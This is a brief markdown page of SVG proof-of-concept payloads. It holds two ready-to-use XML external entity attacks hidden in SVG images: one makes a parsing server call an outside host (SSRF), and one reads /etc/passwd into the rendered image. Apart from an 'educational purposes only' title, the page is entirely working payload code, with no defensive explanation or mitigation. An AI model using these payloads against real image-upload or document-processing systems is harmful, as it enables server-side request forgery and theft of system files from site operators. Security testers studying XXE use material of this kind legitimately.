<h1>Basic SVG Proof Of Concepts - FOR EDUCATIONAL PURPOSES ONLY</h1>

**SSRF**

```
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE svg [
  <!ENTITY xxe SYSTEM "http://my-webserver.com/">
]>
<svg xmlns="http://www.w3.org/2000/svg" width="120" height="120">
  <text x="10" y="30">&xxe;</text>
</svg>
```

**FILE READ**
```
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<svg xmlns="http://www.w3.org/2000/svg" width="120" height="120">
  <text x="10" y="30">&xxe;</text>
</svg>
```
